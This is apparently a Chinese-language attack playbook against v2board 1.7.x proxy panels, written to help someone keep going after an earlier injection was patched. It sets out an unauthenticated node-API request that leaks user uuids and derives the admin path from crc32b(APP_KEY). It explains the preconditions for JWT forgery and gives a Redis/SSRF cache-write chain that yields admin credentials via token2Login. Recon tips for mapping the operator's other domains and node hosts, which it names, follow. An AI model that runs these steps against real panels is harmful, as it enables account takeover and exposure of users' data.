# v2board 服务端接口、后台路径与缓存提权链

适用 v2board 1.7.x（早期 Xboard 同源）。**当 `auth_data` 数组注入被修（500 通用页）时，按本文顺序找下一跳，不要反复换 payload 形态。**

## 1. 节点接口 = 不需要登录中间件的 uuid 出口

- 路由在 `app/Http/Routes/ServerRoute.php`：`ANY /api/v1/server/{class}/{action}`，**整组没有 middleware**，动态 `App::make('\App\Http\Controllers\Server\'.ucfirst($class).'Controller')`。
- 只有 4 个控制器：`UniProxy` / `Deepbwork` / `ShadowsocksTidalab` / `TrojanTidalab`，构造函数统一做：
  ```php
  $token = $request->input('token');
  if (empty($token)) abort(500, 'token is null');
  if ($token !== config('v2board.server_token')) abort(500, 'token is error');
  ```
  严格 `!==`，数组/类型混淆都过不去；`token=0` 也会被 `empty()` 判空。
- 过了之后 `UniProxyController@user` → `ServerService::getAvailableUsers($group_id)`，**select 只有 `id, uuid, speed_limit`**（没有 email/plan_id）。

```bash
# 命中返回 {"users":[{"id":1,"uuid":"...","speed_limit":0},...]}，带 ETag
curl -sk 'https://<panel>/api/v1/server/uniproxy/user?token=<server_token>&node_type=vmess&node_id=1'
# 其他形态：/api/v1/server/deepbwork/user、/shadowsockstidalab/user、/trojanTidalab/user
```

- `server_token` 在 `.env`（后台系统设置里也显示），后台校验 `min:16`，是随机串，**别猜**。
- 它同时存在于每台节点的拉取配置里 → 拿到任一节点的文件读就是这条链的入口。
- 失败一律 500 + 通用文案（debug 关），**没有 oracle**：只有 200 且带 `users` 才算命中。

## 2. 后台 secure_path 的推导

```php
// app/Http/Routes/AdminRoute.php
'prefix' => config('v2board.secure_path',
    config('v2board.frontend_admin_path', hash('crc32b', config('app.key'))))
```

- `.env` 没设 `secure_path` → 前缀就是 **8 位 hex = crc32b(APP_KEY)**；设了则校验 `min:8|regex:/^[\w-]*$/`。
- 用户端首页的 `window.settings` **不含** secure_path；admin SPA 读 `window.settings.secure_path`，而它只在后台首页注入 → 不知道路径就取不到，别在前端 bundle 里找。

## 3. JWT 伪造的现实条件

```php
// AuthService::generateAuthData
JWT::encode(['id'=>$user->id, 'session'=>$guid], config('app.key'), 'HS256');
// AuthService::decryptAuthData
if (!Cache::has($jwt)) { $data = JWT::decode($jwt, new Key(config('app.key'),'HS256'));
  if (!self::checkSession($data['id'], $data['session'])) return false; ... }
```

- 只有 APP_KEY **不够**：还要目标 `id` 在 Redis 里有对应 session（`CacheKey::get('USER_SESSIONS', $id)`）。空列表直接 false。
- 已经签发的 JWT 会按字符串缓存 3600s，同一 JWT 反复用不触发 decode。

## 4. 缓存写入 → 管理员（拿到本机 Redis 或任意 SSRF 时）

```php
// AuthController::token2Login
if ($request->input('verify')) {
    $userId = Cache::get(CacheKey::get('TEMP_TOKEN', $request->input('verify')));
    if (!$userId) abort(500,'Token error');
    $user = User::find($userId);
    return response(['data' => (new AuthService($user))->generateAuthData($request)]);
}
```

链条：写 `TEMP_TOKEN:<code> = 1`（管理员 id）→ `GET /api/v1/passport/auth/token2Login?verify=<code>` → 直接拿管理员 `auth_data`。

- 前置：Redis 未授权（aaPanel/宝塔装的 Redis 常是 `127.0.0.1:6379` 无密码）或任意 SSRF 能发 RESP。
- `CacheKey::get()` 的前缀/分隔符按版本核对，别硬编码；先读源码或 `redis-cli keys '*TEMP_TOKEN*'` 确认形状。
- 这条是**代码推导**，落地前先在目标版本上验证 key 形状与 TTL。

## 5. 已确认没有的面（别再花时间）

- `POST /api/v1/passport/auth/register` 先校验邮箱验证码 → **不能**用「邮箱已存在」枚举用户。
- 登录错误 5 次锁 60 分钟（`password_limit_count` / `password_limit_expire`），按 email 计数。
- `ticket` / `order` / `invite` 全部 `where('user_id', $request->user['id'])`，无 IDOR。
- `getQuickLoginUrl` 只给当前用户签临时码（60s），不能指定 id。
- 源站订阅接口常有 IP 白名单（只放 CF），且面板要求先点「激活订阅」才有 10 分钟窗口；订阅域是 CF Worker 且任意路径都返回同一份 ~1KB 静态订阅时，那是**诱饵**，真实节点列表在 `/api/v1/user/server/fetch`。

## 6. 侧面扩面（正面打不动时）

- **公告就是域名表**：任意账号 `GET /api/v1/user/notice/fetch`，运营公告常写「官网域名更换」，直接吐出同族其它域名（旧域名 → 新域名 → 镜像域）。逐个比对 `/api/v1/guest/comm/config` 的 `app_url` 和 `/api/v1/guest/plan/fetch` 的套餐 id/价格：一致 = 同一实例同一库（不是新面），不一致才是独立部署。
- **分销/跳转域**（注册链接 `?code=` → `red.*` / `bf*.bbredirect.*` → `bas.<域>`）通常是同一实例的另一个 vhost，`app_url` 仍指向主站，别当新目标。
- **节点域名**（`*.bntennode.com` / `*.bbglobedirect.com` / `*bnnodeservice.com`）与面板同族但不同机：22 常开且允许密码，端口面只有代理入站（32xxx/36xxx/37xxx）+ 少量默认 nginx 页，没有面板。
